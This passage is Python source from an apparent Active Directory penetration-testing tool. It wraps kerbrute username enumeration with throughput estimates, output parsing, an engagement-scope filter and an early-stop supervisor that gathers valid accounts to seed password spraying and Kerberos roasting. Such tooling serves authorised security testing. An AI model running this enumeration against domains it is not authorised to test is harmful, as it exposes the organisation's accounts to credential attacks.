"""Kerberos enumeration mixin.

This module provides Kerberos-focused enumeration operations including:
- Ticket artifact discovery (ccache, kirbi, keytab)
- Native Kerberoasting helpers (via kerbad)
- Native AS-REP roasting helpers (via kerbad)

Kerberos protocol operations (TGT, TGS, roasting) use kerbad via
``kerberos_transport``.  impacket.krb5 is intentionally absent from this
module.  See CLAUDE.md § Native Library Source Code for rationale.

INTENTIONALLY KEPT ON IMPACKET (hard stops from migration spec):
- ``rodc_golden_ticket.py`` — PAC forging, stays on impacket permanently
- ``kerberos_key_list.py``  — stays on impacket (DECISION PENDING evaluation)
"""

from __future__ import annotations

from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Callable, Iterable, Optional, List
import subprocess
import shlex
import re
import time

from rich.table import Table

from adscan_internal.core import AuthMode, requires_auth
from adscan_internal.command_runner import CommandSpec, default_runner
from adscan_internal.rich_output import mark_sensitive, print_info_debug
from adscan_internal.services.async_bridge import run_async_sync
from adscan_core.rich_output import (
    print_panel,
    print_table,
    print_info,
    print_info_verbose,
    print_success,
    print_warning,
    print_error,
    is_verbose_mode,
)
from adscan_internal.subprocess_env import (
    command_string_needs_clean_env,
    get_clean_env_for_compilation,
)
from adscan_internal.services.ldap_transport_service import (
    execute_with_ldap_fallback,
    prepare_kerberos_ldap_environment,
    resolve_ldap_target_endpoints,
)
from adscan_internal.services.cooperative_cancellation import (
    CooperativeCancellation,
)
from adscan_internal.integrations.impacket import (
    KerberoastHash,
    ASREPHash,
)
from adscan_internal.services.kerberos_transport import (
    KerberosConfig,
    KerberosTransportError,
    KerberosClockSkewError,
    kerberoast_users,
    asreproast_users,
)
from adscan_internal import telemetry
from adscan_core.interaction import is_non_interactive
from adscan_core.kerberos_roasting import (
    ROASTABLE_SPN_LDAP_FILTER,
    AccountSignals,
    password_is_ad_managed,
)
from adscan_core.tui.patience_notice import (
    PatienceNoticeConfig,
    maybe_show_patience_notice,
)
from adscan_core.tui.progress_dashboard import (
    ProgressDashboard,
    ProgressDashboardConfig,
    format_eta,
)
from adscan_core.tui.stream_runner import (
    StreamedProcessResult,
    stream_command_lines,
)
from adscan_core.rich_output import print_exception


_UF_ACCOUNTDISABLE = 0x0002
_UF_DONT_REQUIRE_PREAUTH = 0x400000


CommandExecutor = Callable[[str, int], subprocess.CompletedProcess[str]]


# --- kerbrute throughput / ETA / cap SSOT -----------------------------------
#
# Calibrated from a real audit run against a lab DC: kerbrute ``userenum`` at
# its Go-default 10 threads sustained ~11 valid-username checks/sec. userenum
# is RTT-bound (one Kerberos AS-REQ round-trip per candidate per worker
# thread), so throughput scales ~linearly with ``--threads``.
_KERBRUTE_BASELINE_THREADS = 10
_KERBRUTE_BASELINE_RATE_PER_SEC = 11.0

# 5x the Go default. Still comfortably RTT-bound against a single DC (no
# packet-flood risk -- see adscan-ad-constraints Sec 10 scale/OPSEC), and
# turns a ~6h "statistically likely usernames" run into roughly an hour.
KERBRUTE_THREADS = 50

# No opted-in run, however large, should be allowed to hang indefinitely.
_KERBRUTE_TIMEOUT_HARD_CAP_SECONDS = 6 * 3600

# Headroom over the raw projection for network jitter / VPN latency.
_KERBRUTE_TIMEOUT_MARGIN = 1.2

# Wall-clock budget (seconds) a wordlist auto-selected without an explicit
# opt-in must complete within.
_KERBRUTE_DEFAULT_BUDGET_SECONDS = 300


def estimate_kerbrute_throughput_per_sec(*, threads: int = KERBRUTE_THREADS) -> float:
    """Estimate kerbrute ``userenum`` throughput (valid usernames/sec).

    Args:
        threads: ``--threads`` value the run will use.

    Returns:
        Estimated candidates-per-second throughput, linearly scaled from the
        calibrated baseline (~11/s @ 10 threads).
    """
    effective_threads = threads if threads > 0 else _KERBRUTE_BASELINE_THREADS
    return _KERBRUTE_BASELINE_RATE_PER_SEC * (
        effective_threads / _KERBRUTE_BASELINE_THREADS
    )


def estimate_kerbrute_duration_seconds(
    count: int, *, threads: int = KERBRUTE_THREADS
) -> float:
    """Project kerbrute ``userenum`` wall-clock duration for ``count`` candidates.

    Args:
        count: Number of username candidates in the wordlist.
        threads: ``--threads`` value the run will use.

    Returns:
        Projected wall-clock seconds, or ``0.0`` for a non-positive count.
    """
    if count <= 0:
        return 0.0
    rate = estimate_kerbrute_throughput_per_sec(threads=threads)
    if rate <= 0:
        return 0.0
    return count / rate


def compute_default_wordlist_cap(
    *,
    target_seconds: int = _KERBRUTE_DEFAULT_BUDGET_SECONDS,
    threads: int = KERBRUTE_THREADS,
) -> int:
    """Largest candidate count that completes unattended within ``target_seconds``.

    Used to cap the default "statistically likely usernames" source so an
    ``audit`` workspace never silently launches an hours-long kerbrute run.

    Args:
        target_seconds: Safe wall-clock budget for an unattended default run.
        threads: ``--threads`` value the run will use.

    Returns:
        Candidate count cap, always >= 1.
    """
    rate = estimate_kerbrute_throughput_per_sec(threads=threads)
    return max(1, round(rate * target_seconds))


def estimate_kerbrute_subprocess_timeout_seconds(
    count: int,
    *,
    floor_seconds: int = 300,
    threads: int = KERBRUTE_THREADS,
) -> int:
    """Subprocess timeout budget covering the full projected run.

    Floors at the caller's existing timeout (so small-wordlist callers, e.g.
    the CN-inference / format-inference validation paths, are unaffected) and
    hard-caps at ~6h so an opted-in run of any size still terminates.

    Args:
        count: Number of username candidates in the wordlist.
        floor_seconds: The caller's pre-existing timeout -- never go below it.
        threads: ``--threads`` value the run will use.

    Returns:
        Subprocess timeout in whole seconds.
    """
    projected = (
        estimate_kerbrute_duration_seconds(count, threads=threads)
        * _KERBRUTE_TIMEOUT_MARGIN
    )
    return int(min(_KERBRUTE_TIMEOUT_HARD_CAP_SECONDS, max(floor_seconds, projected)))


# ``shell.spawn_command``-shaped callable: returns a text-mode Popen (or None).
# Threaded in by the CLI so the userenum live counter can be driven from
# kerbrute's STREAMING stdout instead of polling its buffered ``-o`` file.
SpawnCommand = Callable[..., "subprocess.Popen[str] | None"]


# Single source of truth for parsing kerbrute's live ``[+] VALID USERNAME``
# stdout lines. kerbrute wraps each hit in ANSI colour codes and a leading
# log prefix, e.g. (ESC shown literally):
#   \x1b[32m2026/06/11 12:42:12 >  [+] VALID USERNAME:\t adscan@lab.local\x1b[0m
# The marker text survives the colour codes, so a simple substring test is
# robust; the user is extracted by the shared ``_parse_userenum_output`` regex.
_KERBRUTE_VALID_USERNAME_MARKER = "VALID USERNAME"

# Marker kerbrute prints (ONLY with ``-v``) for an ATTEMPTED-but-invalid user,
# e.g. (ANSI/prefix omitted):
#   [!] invalidxyz@lab.local - User does not exist
#   [!] guest@lab.local - USER LOCKED OUT
# Empirically confirmed against lab.local @ 10.99.0.1 (kerbrute v1.0.3): with
# ``-v`` kerbrute emits ONE line per attempted username -- valid AND invalid --
# so counting (valid + invalid) attempt lines yields a DETERMINATE tested/total
# bar. Without ``-v`` only ``[+] VALID USERNAME`` lines appear (indeterminate).
# These invalid markers carry a ``user@domain`` token too, which is exactly why
# the username extractor below is ``VALID USERNAME``-anchored (see warning).
_KERBRUTE_INVALID_USER_MARKER = "[!]"


def _is_kerbrute_attempt_line(line: str, domain: str) -> bool:
    """True if ``line`` is a kerbrute per-attempt log line (valid OR invalid).

    Drives the DETERMINATE progress counter: with ``-v`` kerbrute logs one such
    line for every username it tested, so counting them gives a true
    ``tested / total`` bar. A line counts as an attempt when it carries an
    ``@`` token AND is either a ``[+] VALID USERNAME`` hit or a
    ``[!] ... - User does not exist`` / ``USER LOCKED OUT`` miss. Banner /
    ``Using KDC(s)`` / ``Done!`` lines have no ``user@domain`` token and are
    excluded, so the count never over-shoots ``total``.

    Args:
        line: One raw kerbrute output line (ANSI codes / prefix tolerated).
        domain: Target domain (kept for signature symmetry / future anchoring).

    Returns:
        True when the line represents exactly one tested username.
    """
    text = str(line)
    if "@" not in text:
        return False
    if _KERBRUTE_VALID_USERNAME_MARKER in text:
        return True
    if _KERBRUTE_INVALID_USER_MARKER in text:
        # An invalid / locked-out attempt line (only emitted under ``-v``).
        return True
    return False


def _parse_userenum_output_lines(lines: "list[str] | Iterable[str]", domain: str) -> list[str]:
    """Extract unique VALID usernames from kerbrute ``userenum`` output lines.

    Single source of truth for turning kerbrute output (whether stdout streamed
    line-by-line or the on-disk ``-o`` file read whole) into the deduplicated,
    lowercased, first-seen-ordered list of *valid* usernames. Used by the live
    streaming parser, the success path, and the timeout / non-zero-exit recovery
    paths so behaviour stays identical across all of them.

    WARNING -- ``VALID USERNAME``-anchored on purpose. kerbrute run with ``-v``
    (which the determinate live bar requires) ALSO logs invalid attempts as
    ``[!] invalidxyz@lab.local - User does not exist`` -- to BOTH stdout and the
    ``-o`` file. Those lines carry a ``user@domain`` token, so a parser that
    accepted any ``@domain`` token would mis-report every invalid / locked user
    as valid. We therefore only accept lines containing the ``VALID USERNAME``
    marker. This keeps credential capture correct whether or not ``-v`` is set.

    Args:
        lines: Iterable of raw kerbrute output lines (any ANSI colour codes and
            log prefixes are tolerated; the ``user@domain`` token is extracted).
        domain: Target Active Directory domain, used to anchor the extraction
            regex.

    Returns:
        List of unique valid usernames (lowercase), in first-seen order.
    """
    usernames: list[str] = []
    seen: set[str] = set()

    for raw_line in lines:
        line = str(raw_line).strip()
        if not line or "@" not in line:
            continue

        # Only a genuine ``[+] VALID USERNAME`` hit is a valid user. Invalid /
        # locked attempt lines (``[!] ... - User does not exist``) emitted under
        # ``-v`` also contain ``user@domain`` and MUST NOT be treated as valid.
        if _KERBRUTE_VALID_USERNAME_MARKER not in line:
            continue

        # Kerbrute prints lines like:
        #   [+] VALID USERNAME: user@domain.local
        # We perform a best-effort extraction of the `user` part.
        match = re.search(
            rf"\b([A-Za-z0-9._$-]+)@{re.escape(domain)}\b", line, re.IGNORECASE
        )
        if not match:
            # Fallback: look for any token containing '@'.
            token_user: Optional[str] = None
            for token in line.split():
                if "@" in token:
                    token_user = token.split("@", 1)[0]
                    break
            if not token_user:
                continue
            candidate = token_user
        else:
            candidate = match.group(1)

        user = (candidate or "").strip().lower()
        if not user or user == "ronnie":
            # Preserve original behaviour that skipped the lab author user.
            continue
        if user in seen:
            continue
        seen.add(user)
        usernames.append(user)

    return usernames


# Diagnostic categories for the AS-REQ response-code distribution kerbrute
# reports one line per attempted username (with ``-v``). The verdict text in
# each line maps 1:1 onto the underlying KDC response code, so tallying them
# tells "0 valid users" (a legitimate miss -- the org's naming convention was
# not in the candidate list) APART FROM a silent transport failure (kerbrute
# produced no per-candidate responses at all). This is the difference the
# ``✓ users 0 ⚠ errors 0`` summary alone cannot show.
_USERENUM_DIST_KEYS = ("valid", "unknown_principal", "locked", "other")


def _classify_userenum_response_distribution(
    lines: "Iterable[str]",
) -> dict[str, int]:
    """Tally kerbrute per-attempt verdicts into AS-REQ response-code buckets.

    Each bucket maps onto the KDC response the verdict implies:

    * ``valid`` -> ``[+] VALID USERNAME`` == ``KRB5KDC_ERR_PREAUTH_REQUIRED``
      (a real, enabled principal that requires pre-auth: an enumeration HIT).
    * ``unknown_principal`` -> ``[!] ... - User does not exist`` ==
      ``KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN`` (the expected MISS: the candidate is
      not a real user).
    * ``locked`` -> ``[!] ... - USER LOCKED OUT`` (a real principal, locked).
    * ``other`` -> any other ``[!]`` attempt line (network error / timeout /
      an unclassified KDC error verdict).

    Pure and defensive: never raises, tolerates ANSI codes and log prefixes.

    Args:
        lines: Iterable of raw kerbrute output lines.

    Returns:
        Mapping of each bucket in ``_USERENUM_DIST_KEYS`` to its count.
    """
    dist = {key: 0 for key in _USERENUM_DIST_KEYS}
    for raw_line in lines:
        line = str(raw_line)
        if "@" not in line:
            continue
        if _KERBRUTE_VALID_USERNAME_MARKER in line:
            dist["valid"] += 1
            continue
        if _KERBRUTE_INVALID_USER_MARKER not in line:
            continue
        lowered = line.lower()
        if "does not exist" in lowered:
            dist["unknown_principal"] += 1
        elif "locked" in lowered:
            dist["locked"] += 1
        else:
            dist["other"] += 1
    return dist


def _format_userenum_response_distribution(
    dist: dict[str, int],
    *,
    marked_domain: str,
    candidate_count: int,
) -> str:
    """Render the AS-REQ response-code distribution as one diagnostic line."""
    total = sum(dist.get(key, 0) for key in _USERENUM_DIST_KEYS)
    summary = (
        f"Kerberos user-enum AS-REQ response distribution for {marked_domain}: "
        f"valid/PREAUTH_REQUIRED={dist.get('valid', 0)}, "
        f"unknown-principal/C_PRINCIPAL_UNKNOWN={dist.get('unknown_principal', 0)}, "
        f"locked-out={dist.get('locked', 0)}, "
        f"network-timeout-other={dist.get('other', 0)}, "
        f"total-responses={total}, candidates={candidate_count}"
    )
    if total == 0:
        summary += (
            " -- no per-candidate responses parsed: likely a silent transport "
            "failure (DC unreachable on 88 / no AS-REQ answers), NOT a genuine "
            "0-result"
        )
    elif dist.get("valid", 0) == 0:
        summary += (
            " -- responses received but zero valid users: the naming convention "
            "is likely not represented in this candidate list (a genuine 0-result)"
        )
    return summary


def _userenum_wordlist_in_scope(
    wordlist: str, *, domain: str, output_file: Path
) -> "tuple[str, Path | None]":
    """The word list a user enumeration may send, under the engagement scope.

    Returns ``(path, copy)``. Without an asset scope it is the caller's own list
    and no copy (no cost, nothing written). With one, the candidates are
    streamed through the scope SSOT (one verdict per name, through the shared
    account-list seam) into a copy beside the tool's output file, holding only
    the names that may be asked about; ``copy`` is that file, for the caller to
    remove afterwards. A list that cannot be checked is not sent: ``("", None)``.
    """
    try:
        from adscan_internal.services.engagement_scope_principals import (  # noqa: PLC0415
            principal_scope_predicate_for_session,
        )

        allowed = principal_scope_predicate_for_session(domain)
    except Exception as exc:  # noqa: BLE001 - an unreadable scope is never a permission
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_warning(
            "Kerberos user enumeration not run: the candidate names could not be "
            "checked against the engagement scope."
        )
        return "", None
    if allowed is None:
        return wordlist, None
    copy = output_file.with_name(f"{output_file.name}.in-scope-candidates.txt")
    kept = 0
    left_out = 0
    try:
        copy.parent.mkdir(parents=True, exist_ok=True)
        with (
            open(wordlist, encoding="utf-8", errors="ignore") as source,
            open(copy, "w", encoding="utf-8") as target,
        ):
            for line in source:
                name = line.strip()
                if not name:
                    continue
                if allowed(name):
                    target.write(f"{name}\n")
                    kept += 1
                else:
                    left_out += 1
    except Exception as exc:  # noqa: BLE001 - an unchecked list is never sent
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        _remove_userenum_scope_copy(copy)
        print_warning(
            "Kerberos user enumeration not run: the candidate names could not be "
            "checked against the engagement scope."
        )
        return "", None
    if left_out:
        noun = "name" if left_out == 1 else "names"
        print_info(
            f"Kerberos user enumeration left out {left_out} candidate {noun} that the "
            "engagement scope excludes or that could not be confirmed inside it."
        )
    if not kept:
        _remove_userenum_scope_copy(copy)
        print_info(
            "Kerberos user enumeration not run: no candidate name is inside the engagement scope."
        )
        return "", None
    return str(copy), copy


def _remove_userenum_scope_copy(copy: "Path | None") -> None:
    """Remove the scope-filtered word list copy (best effort)."""
    if copy is None:
        return
    try:
        copy.unlink(missing_ok=True)
    except OSError as exc:
        print_info_debug(f"[userenum] could not remove the scope-filtered word list: {exc}")


def _default_executor(command: str, timeout: int) -> subprocess.CompletedProcess[str]:
    """Execute a command using the shared command runner.

    Args:
        command: Command string to execute.
        timeout: Timeout in seconds.

    Returns:
        Completed process result.
    """
    use_clean_env = command_string_needs_clean_env(command)
    cmd_env = get_clean_env_for_compilation() if use_clean_env else None
    return default_runner.run(
        CommandSpec(
            command=command,
            timeout=timeout,
            shell=True,
            capture_output=True,
            text=True,
            check=False,
            env=cmd_env,
        )
    )


# --- Auto-detect broad-sweep early-stop supervisor --------------------------
#
# "Detect the username format automatically" streams the LARGE username
# wordlist through kerbrute live and STOPS DYNAMICALLY as soon as we have enough
# real users -- rather than guessing the naming pattern from a small inference
# list, which returned zero users whenever the client's convention was not in
# that list. The supervisor watches the live valid-hit stream and, when the stop
# policy fires, triggers the SAME cooperative-cancellation stop path the operator
# Ctrl+C uses, so the kerbrute subprocess is torn down cleanly and the usernames
# found so far are kept.
#
# Stop policy (stop when ANY of these fires):
#   1. target  -- ``target_user_count`` valid users found (enough to both infer
#      the dominant pattern AND directly seed spraying/roasting).
#   2. idle    -- after >= 1 user, ``idle_timeout_seconds`` with no new valid
#      user (diminishing returns; the dense name-space is likely exhausted).
#   3. hard cap -- ``hard_cap_seconds`` total wall-clock, stop regardless.
# Before the first hit ONLY the hard cap applies -- the first user is the most
# valuable, so we never abort early before finding anything.
#
# All timing uses ``time.monotonic()`` -- NEVER ``time.time()``: the Kerberos
# clock-skew step physically steps the host wall clock mid-scan, so a wall-clock
# deadline can jump and mis-fire (the ``scan_timeline.py`` bug pattern).
_AUTO_DETECT_TARGET_USERS = 5
_AUTO_DETECT_IDLE_TIMEOUT_SECS = 90.0
_AUTO_DETECT_HARD_CAP_SECS = 300.0


@dataclass
class KerberosEarlyStopSupervisor:
    """Dynamic early-stop policy for the auto-detect broad username sweep.

    Fed the running valid-user count from the live kerbrute stream via
    :meth:`note_valid_hit`; polled between lines via :meth:`should_stop` by the
    streamer's cooperative-cancellation seam. When a stop condition fires it
    latches :attr:`stop_reason` and returns ``True`` so the existing
    cooperative-stop path tears the kerbrute process down cleanly (the usernames
    found so far are then recovered exactly like a timeout's partial output).

    The supervisor is a plain policy object owned by the CLI, which reads
    :attr:`stop_reason` / :attr:`found_count` after the run to explain WHY the
    sweep stopped. It never touches the subprocess, the operator cancellation,
    or the network -- separation of concerns is deliberate.
    """

    target_user_count: int = _AUTO_DETECT_TARGET_USERS
    idle_timeout_seconds: float = _AUTO_DETECT_IDLE_TIMEOUT_SECS
    hard_cap_seconds: float = _AUTO_DETECT_HARD_CAP_SECS
    _clock: Callable[[], float] = time.monotonic
    _start_monotonic: Optional[float] = field(default=None, init=False, repr=False)
    _last_hit_monotonic: Optional[float] = field(default=None, init=False, repr=False)
    _found: int = field(default=0, init=False)
    stop_reason: Optional[str] = field(default=None, init=False)

    def start(self) -> None:
        """Arm the supervisor at the start of a run (resets all counters)."""
        self._start_monotonic = self._clock()
        self._last_hit_monotonic = None
        self._found = 0
        self.stop_reason = None

    def _ensure_started(self) -> float:
        """Return the run start time, lazily arming if ``start`` was not called."""
        if self._start_monotonic is None:
            self._start_monotonic = self._clock()
        return self._start_monotonic

    def note_valid_hit(self, total_found: int) -> None:
        """Record the current cumulative valid-user count and refresh the idle timer."""
        self._ensure_started()
        self._found = max(self._found, int(total_found))
        self._last_hit_monotonic = self._clock()

    @property
    def found_count(self) -> int:
        """Cumulative valid users observed so far."""
        return self._found

    def elapsed_seconds(self) -> float:
        """Wall-clock seconds since the run was armed."""
        start = self._start_monotonic
        if start is None:
            return 0.0
        return max(0.0, self._clock() - start)

    def seconds_since_last_hit(self) -> Optional[float]:
        """Seconds since the last valid hit, or ``None`` before the first hit."""
        if self._last_hit_monotonic is None:
            return None
        return max(0.0, self._clock() - self._last_hit_monotonic)

    def should_stop(self) -> bool:
        """True when any stop condition fires; latches :attr:`stop_reason`."""
        start = self._ensure_started()
        now = self._clock()
        elapsed = max(0.0, now - start)
        # Target -- enough real users to infer the pattern AND seed spray/roast.
        if self.target_user_count > 0 and self._found >= self.target_user_count:
            self.stop_reason = "target"
            return True
        # Hard cap -- bound the total wall-clock regardless of hits.
        if self.hard_cap_seconds > 0 and elapsed >= self.hard_cap_seconds:
            self.stop_reason = "hard_cap"
            return True
        # Idle -- only AFTER the first hit; before any hit only the hard cap
        # applies (never abort early before finding the first, most-valuable user).
        if (
            self._found >= 1
            and self._last_hit_monotonic is not None
            and self.idle_timeout_seconds > 0
            and (now - self._last_hit_monotonic) >= self.idle_timeout_seconds
        ):
            self.stop_reason = "idle"
            return True
        return False

    def status_line(self) -> str:
        """One-line live status for the dashboard footer (English only)."""
        target = self.target_user_count
        elapsed = format_eta(self.elapsed_seconds())
        since = self.seconds_since_last_hit()
        if self._found <= 0:
            hit_part = "no valid users yet"
        elif since is None:
            hit_part = f"found {self._found}/{target} target users"
        else:
            hit_part = (
                f"found {self._found}/{target} target users · "
                f"{format_eta(since)} since last hit"
            )
        return (
            f"broad sweep · {hit_part} · elapsed {elapsed} · auto-stop at "
            f"{target} users / {format_eta(self.idle_timeout_seconds)} idle / "
            f"{format_eta(self.hard_cap_seconds)} cap"
        )


# Number of most-recent VALID usernames to show in the dashboard's bounded
# "recent found" window. DISPLAY cap only (the -o file keeps every hit).
_USERENUM_RECENT_HITS = 10


def _build_userenum_dashboard(total: "int | None" = None) -> ProgressDashboard:
    """User-enumeration dashboard driven by kerbrute's streaming stdout.

    kerbrute buffers its ``-o`` output file (Go ``bufio`` writer, flushed in
    chunks / at close), so counting lines in that file reads 0 until the
    process exits and then jumps. kerbrute's STDOUT, by contrast, flushes one
    log line per ATTEMPTED username in real time (with ``-v``), so the streamer
    can drive a true progress bar from what it parses.

    Two modes, selected by ``total``:

    * **Determinate** (``total`` is the userlist line count, the number of
      usernames kerbrute will test): a real ``tested / N`` bar + rate + ETA,
      ticked from the per-attempt lines kerbrute emits under ``-v``. This is
      the preferred mode -- the operator sees how many of N have been tried.
    * **Indeterminate** (``total is None``): spinner + elapsed + "found N so
      far", ticked from ``[+] VALID USERNAME`` hits only. Used when the
      userlist size is unknown or when ``-v`` per-attempt lines are absent.

    Args:
        total: Number of candidate usernames (userlist line count) for the
            determinate bar, or ``None`` for the indeterminate spinner mode.

    Returns:
        A configured :class:`ProgressDashboard`.
    """
    return ProgressDashboard(
        ProgressDashboardConfig(
            title="Kerberos user enumeration",
            total=total if (total and total > 0) else None,
            unit="users",
            last_item_type="user",
            # Bounded rolling list of the most-recent VALID usernames. The
            # deque(maxlen=K) cap keeps the panel a fixed height even at scale
            # (1000+ hits) so the LiveSession alt-screen never leaks ghost
            # frames (CLAUDE.md stable-line-count rule). DISPLAY-ONLY: the
            # authoritative capture stays the kerbrute ``-o`` file.
            recent_max=_USERENUM_RECENT_HITS,
            recent_item_type="user",
            recent_label="found",
        )
    )


# Coalesce dashboard frames to at most one per this many attempt lines, so a
# 100k-username run does not push 100k Rich renders (the LiveSession caps to
# ~8 FPS, but skipping the render call entirely is cheaper still). A VALID hit
# always forces an immediate frame regardless of this cap so "found N" never
# lags. Tuned for a 100k list: ~200 frames total on the progress bar.
_USERENUM_FRAME_EVERY_N_ATTEMPTS = 500


def _stream_userenum_into_dashboard(
    spawn: "SpawnCommand",
    cmd: str,
    timeout: int,
    domain: str,
    dashboard: "ProgressDashboard",
    *,
    total: "int | None" = None,
    cancellation: "CooperativeCancellation | None" = None,
    early_stop: "KerberosEarlyStopSupervisor | None" = None,
) -> "StreamedProcessResult | None":
    """Stream kerbrute ``userenum`` stdout, driving the live progress bar.

    Spawns kerbrute through the shared :func:`stream_command_lines` streamer
    (which uses ``shell.spawn_command`` -- preserving the PyInstaller clean-env
    handling -- enforces its own wall-clock budget, and drains the remaining
    output). The per-line callback parses each line as kerbrute flushes it:

    * Every ATTEMPTED-username line (``[+] VALID USERNAME`` hit OR ``[!] ...``
      miss, both emitted under ``-v``) increments ``tested`` and -- in
      determinate mode (``total`` known) -- ticks the ``tested / N`` bar with
      the current username, so the operator sees ``X/N · Y% · current user``
      climbing DURING the run.
    * Every ``[+] VALID USERNAME`` hit additionally bumps the ``found`` count
      (rendered in the success-counter row) and forces an immediate frame.

    Dashboard frames are coalesced (one per ``_USERENUM_FRAME_EVERY_N_ATTEMPTS``
    attempts, plus one per valid hit) so a huge userlist does not thrash the
    render. On clean stream close the bar is snapped to ``tested`` so the final
    frame is honest even if the last batch was below the coalesce threshold.

    The ``-o`` output file written by kerbrute itself (via the ``-o`` flag in
    ``cmd``) is left untouched and remains the authoritative source for the
    downstream credential-capture parsing; streaming only drives the counter.

    Args:
        spawn: ``shell.spawn_command``-shaped callable.
        cmd: Fully-built kerbrute command string (already shell-quoted).
        timeout: Wall-clock budget in seconds.
        domain: Target domain, used to anchor the username-extraction regex.
        dashboard: Live dashboard to drive.
        total: Userlist line count for the determinate bar, or ``None`` for the
            indeterminate "found N" mode.
        cancellation: Optional cooperative-cancellation token (operator
            Ctrl+C / platform "Stop" sentinel). When it fires mid-run the
            kerbrute process is stopped exactly like a wall-clock timeout --
            the caller tells the two apart via ``result.cancelled`` and
            recovers the usernames found before the stop the same way it
            recovers a timeout's partial output.
        early_stop: Optional :class:`KerberosEarlyStopSupervisor` for the
            auto-detect broad sweep. Fed the running valid-user count per hit
            and polled between lines alongside ``cancellation``; when its
            target / idle / hard-cap policy fires the process is stopped via the
            same ``cancelled`` path. Its live status also drives the dashboard's
            footer line so the operator sees the early-stop budget in real time.

    Returns:
        A :class:`StreamedProcessResult` on completion, or ``None`` if the
        process could not be spawned (caller falls back to the blocking path).
    """
    determinate = bool(total and total > 0)
    seen_valid: set[str] = set()
    state = {"tested": 0}

    def _report_tested_to_step() -> None:
        # Carry "N of M tried" to the active scan-control long step, so a stop's
        # declared gap and the web event say how far the enumeration got. The
        # enum runs directly inside the user-enum long step (cli_cooperative_stop),
        # so the active step is that one. Best-effort; never breaks the run.
        try:
            from adscan_core.scan_control import scan_control  # noqa: PLC0415

            step = scan_control().current_step()
            if step is not None and getattr(step, "long", False):
                step.progress(done=state["tested"])
        except Exception:  # noqa: BLE001 — progress reporting never breaks the run
            pass

    def _push_frame(last: "str | None") -> None:
        _report_tested_to_step()
        try:
            if early_stop is not None:
                # Live early-stop budget footer (found N/target · idle · cap).
                dashboard.set_budget_line(early_stop.status_line())
            if determinate:
                # done = usernames tested so far (clamped to total by the bar);
                # success = valid hits so far. last = the current username (raw;
                # masked at render -- CLAUDE.md TeeConsole invariant).
                dashboard.update(
                    done=state["tested"],
                    success=len(seen_valid),
                    last=last,
                )
            else:
                # Indeterminate: both the header ("found N", reads done) and the
                # counter row ("✓ users N", reads success) track the valid-hit
                # count, so pass success= as well -- otherwise the counter row
                # stays stuck at 0 while the header advances (they disagree).
                dashboard.update(
                    done=len(seen_valid),
                    success=len(seen_valid),
                    last=last,
                )
        except Exception:  # noqa: BLE001 -- render must not abort the run
            pass

    def _on_line(line: str) -> None:
        is_valid = _KERBRUTE_VALID_USERNAME_MARKER in line
        is_attempt = _is_kerbrute_attempt_line(line, domain)

        current_user: "str | None" = None
        if is_valid:
            # Reuse the canonical parser so streamed + on-disk parsing agree.
            for user in _parse_userenum_output_lines([line], domain):
                if user not in seen_valid:
                    # Feed the RAW username into the bounded "recent found"
                    # window (masked at render -- TeeConsole invariant). The
                    # dashboard caps the displayed rows; this never drops a
                    # hit from the authoritative -o file.
                    try:
                        dashboard.record_recent(user)
                    except Exception:  # noqa: BLE001 -- render must not abort run
                        pass
                current_user = user
                seen_valid.add(user)
                # Feed the early-stop supervisor the fresh cumulative count so
                # its target / idle policy can fire on the next poll.
                if early_stop is not None:
                    early_stop.note_valid_hit(len(seen_valid))

        if not is_attempt:
            return
        state["tested"] += 1

        # A valid hit always forces an immediate frame (so "found N" never
        # lags); otherwise coalesce to one frame per N attempts.
        if is_valid or (state["tested"] % _USERENUM_FRAME_EVERY_N_ATTEMPTS == 0):
            _push_frame(current_user)

    def _on_drain() -> None:
        # Snap the bar to the final tested count on clean close, so the last
        # frame is honest even if the trailing batch was below the threshold.
        _push_frame(None)

    def _should_cancel() -> bool:
        # Auto early-stop (target / idle / hard-cap) and the operator/platform
        # cooperative stop converge on the ONE ``cancelled`` teardown path.
        if early_stop is not None and early_stop.should_stop():
            return True
        if cancellation is not None and cancellation.should_stop():
            return True
        return False

    has_stop = early_stop is not None or cancellation is not None
    return stream_command_lines(
        spawn,
        command=cmd,
        timeout_seconds=timeout,
        on_line=_on_line,
        on_drain=_on_drain,
        should_cancel=_should_cancel if has_stop else None,
        on_cancel=(lambda: _push_frame(None)) if has_stop else None,
    )


def _run_userenum_with_dashboard(
    exec_fn: "CommandExecutor",
    cmd: str,
    timeout: int,
    count_found: Callable[[], int],
    *,
    spawn: "SpawnCommand | None" = None,
    domain: str = "",
    total: "int | None" = None,
    cancellation: "CooperativeCancellation | None" = None,
    early_stop: "KerberosEarlyStopSupervisor | None" = None,
) -> "subprocess.CompletedProcess[str]":
    """Run kerbrute ``userenum`` under a live progress dashboard.

    Preferred path (``spawn`` provided): stream kerbrute's stdout via
    :func:`_stream_userenum_into_dashboard`, parsing each per-attempt line as it
    flushes. When ``total`` (the userlist line count) is known, this drives a
    DETERMINATE ``tested / N`` bar -- the operator sees how many of N have been
    tried plus how many were valid -- otherwise a "found N" spinner. kerbrute
    still writes its ``-o`` file itself, which stays authoritative for
    downstream parsing -- streaming only drives the counter.

    Fallback path (no ``spawn``, or streaming/dashboard setup fails): run the
    blocking ``exec_fn`` in a worker thread and tick the counter by polling
    ``count_found`` (the legacy ``-o``-file VALID-line count). The thread is
    always joined, so it never leaks; ``fut.result()`` re-raises any exception
    (including ``subprocess.TimeoutExpired``) so the caller's error handling is
    preserved exactly.

    Args:
        exec_fn: Blocking executor ``(cmd, timeout) -> CompletedProcess`` used
            as the fail-safe fallback.
        cmd: Fully-built kerbrute command string.
        timeout: Subprocess / wall-clock timeout in seconds.
        count_found: Callable returning the current "found N" count from the
            ``-o`` output file (used only by the blocking fallback).
        spawn: Optional ``shell.spawn_command``-shaped callable enabling the
            live-streaming path.
        domain: Target domain, threaded to the streaming parser.
        total: Userlist line count for the determinate ``tested / N`` bar, or
            ``None`` for the indeterminate "found N" mode.
        cancellation: Optional cooperative-cancellation token, forwarded to
            :func:`_stream_userenum_into_dashboard`. ``None`` (the default)
            preserves the exact legacy behaviour for every caller that has
            not opted in.

    Returns:
        The :class:`subprocess.CompletedProcess` (or
        :class:`StreamedProcessResult`, which is CompletedProcess-shaped)
        produced by the run.
    """
    import concurrent.futures
    import time as _time

    try:
        dashboard = _build_userenum_dashboard(total)
    except Exception:  # noqa: BLE001 -- dashboard build must never block the scan
